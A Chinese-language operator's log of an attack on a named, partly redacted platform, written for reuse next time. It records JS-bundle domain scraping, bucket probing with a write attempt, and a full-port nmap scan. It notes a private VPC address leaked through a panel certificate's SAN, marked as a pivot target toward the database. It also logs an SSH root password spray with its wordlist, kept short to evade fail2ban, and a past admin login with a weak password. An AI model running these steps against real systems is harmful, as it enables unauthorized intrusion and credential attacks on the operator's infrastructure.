# 实录：OSS 远程配置总开关 + 双域同源 + 证书 SAN 泄 VPC

案例：<目标IM>云枢（慈善互助盘，Laravel 12 + Sanctum，CN 抗封多线）。
一手命令与真实回显，供下次直接复用。

## 1. 从 H5 entry 抽到远程配置与全部后端域

```bash
curl -sk https://h5.<brand>/ -o h5_idx.html
grep -oE '(src|href)="[^"]+\.js"' h5_idx.html
# → /assets/main-D42EV5UU.js（Vite 哈希命名）
curl -sk https://h5.<brand>/assets/main-D42EV5UU.js -o h5_main.js
grep -oE 'https?://[a-zA-Z0-9._-]+' h5_main.js | sort | uniq -c | sort -rn
```

命中三条：

```
 1  https://x.<brand>                              ← 第二 API 域
 1  https://v1.<brand>                             ← 主 API 域
 1  https://remote-message.oss-cn-hongkong.aliyuncs.com   ← 远程配置桶
```

配置常量原位可读（无需解混淆）：

```js
const kg = "https://remote-message.oss-cn-hongkong.aliyuncs.com/app-config.json",
      _g = { api_origins: ["https://x.<目标>.xin", "https://v1.<目标IM>.xyz"] };
```

同时 entry 首页 inline script 里还有：

```js
if(location.protocol==="http:" && /^(zsys\.net|zsyss\.cc)$/.test(location.hostname))
    location.replace("https://"+location.host+...)
```

→ `zsys.net` / `zsyss.cc` = 下一批预埋主域（当前 NXDOMAIN）。

## 2. 桶定性（4 发）

```bash
B=https://remote-message.oss-cn-hongkong.aliyuncs.com
curl -s "$B/"                        # NoSuchKey, <Key>index.html</Key> → 静态网站模式
curl -s "$B/?list-type=2&max-keys=20" # 同样 NoSuchKey（非 ListBucketResult）→ 列举关闭
curl -s "$B/app-config.json"          # 200 {"api_origins":[...]}
curl -s -X PUT --data zqtest "$B/probe-$$.txt"   # 403 AccessDenied ... bucket acl → 只读
```

18 个常见 key 猜测（`notice.json` / `version.json` / `manifest.json` / `messages/<id>.json` /
`users/<id>.json` / `<id>.json` …）**只有 `app-config.json` 存在**，桶里不含用户数据。

**结论模板**：对象可公开读、列举关闭、写入被 ACL 拒 → 只能作情报源（全部后端域），不能作数据源、
也不能做客户端劫持。

## 3. 双域同源证据链（三步）

| 探测 | `x.<brand>` | `v1.<brand>` |
|---|---|---|
| `/api/v1/settings` | 200 同 body | 200 同 body |
| `/api/v1/content/1` | 200 / 4597 B | 200 / 4597 B |
| `/api/v1/content/999999999999999999999` | **500 / 33 B** `{"message":"Server Error"}` | **500 / 33 B** 同 |
| `/api/v1/v3/communities/abc` | 404 同文 | 404 同文 |
| 同组账密登录 | 200，`account=144****1667` | 200，同 |
| `/api/v1/me` | 结构一致 | 结构一致 |

**等长 500 + 同账密登录成功 + `/me` 同结构 = 同一代码库同一数据库同一 Resource 层。**
换域不解锁打码字段，这条路直接判死，回头打别的面。

## 4. 证书 SAN 泄内网（这一步最值钱）

运营方自有裸 IP（下载页/分发后台那台）全端口扫：

```bash
nmap -Pn -n -p- --min-rate 3000 --max-retries 1 -T4 <IP>
```

```
22    ssh    OpenSSH 9.6p1 Ubuntu-3ubuntu13.20
80    http   nginx
443   https  nginx
888   http   nginx 默认 vhost → 403
25158 https  nginx 默认 vhost → 404      ← 非常规高位端口
```

高位端口那张自签证书：

```bash
openssl s_client -connect <IP>:25158 -servername <any-host> </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -issuer -ext subjectAltName
```

```
subject = C=CN, O=<IP>, CN=<IP>
issuer  = C=CA, O=宝塔面板, CN=宝塔面板
SAN     = IP Address:<公网>, IP Address:172.27.10.175     ← VPC 私网
```

- **宝塔面板**签的自签证书把所有网卡 IP 都写进 SAN → 拿到机器 VPC 地址。
- 该私网段就是应用库（阿里云 RDS）所在网段：对外 HTTP 面拿不到的东西，拿到 VPC 内任意一台机器
  执行权就能 `SELECT` 出来。记成 pivot 目标。
- 高位端口打 `GET /` / `/login` / `/BTpanel` / `/pma` 全 404 = 默认 vhost，没挂应用，停手。

## 5. 同机 SSH 微喷（10-20 发即停）

运营方爱用 `admin888` 一类口令（下载后台确为此口令登进），但 SSH：

```
root × [admin888, Admin888, admin123, Admin123, a123456, 123456, admin@888, Root888,
        root888, zhongshan888] → 全 AuthenticationException
```

十发不中即停，避免 fail2ban 把出口封了影响后续 HTTP 面。

## 6. 资产表更新

| 资产 | 用途 |
|---|---|
| `v1.<brand>` ≡ `x.<brand>` | 同一 Laravel，双 CDN 边缘 |
| `h5.<brand>` | H5 前端（Vite bundle） |
| `<bucket>.oss-cn-hongkong.aliyuncs.com` | 只读远程配置（api_origins 总开关） |
| `zsys.net` / `zsyss.cc` | 预埋下一批主域（未解析） |
| `<IP>` 22/80/443/888/25158 | 运营方自有 ECS；**SAN 172.27.10.175** |
| `ddfa.cc` | 活码域（01/02/03 三台） |
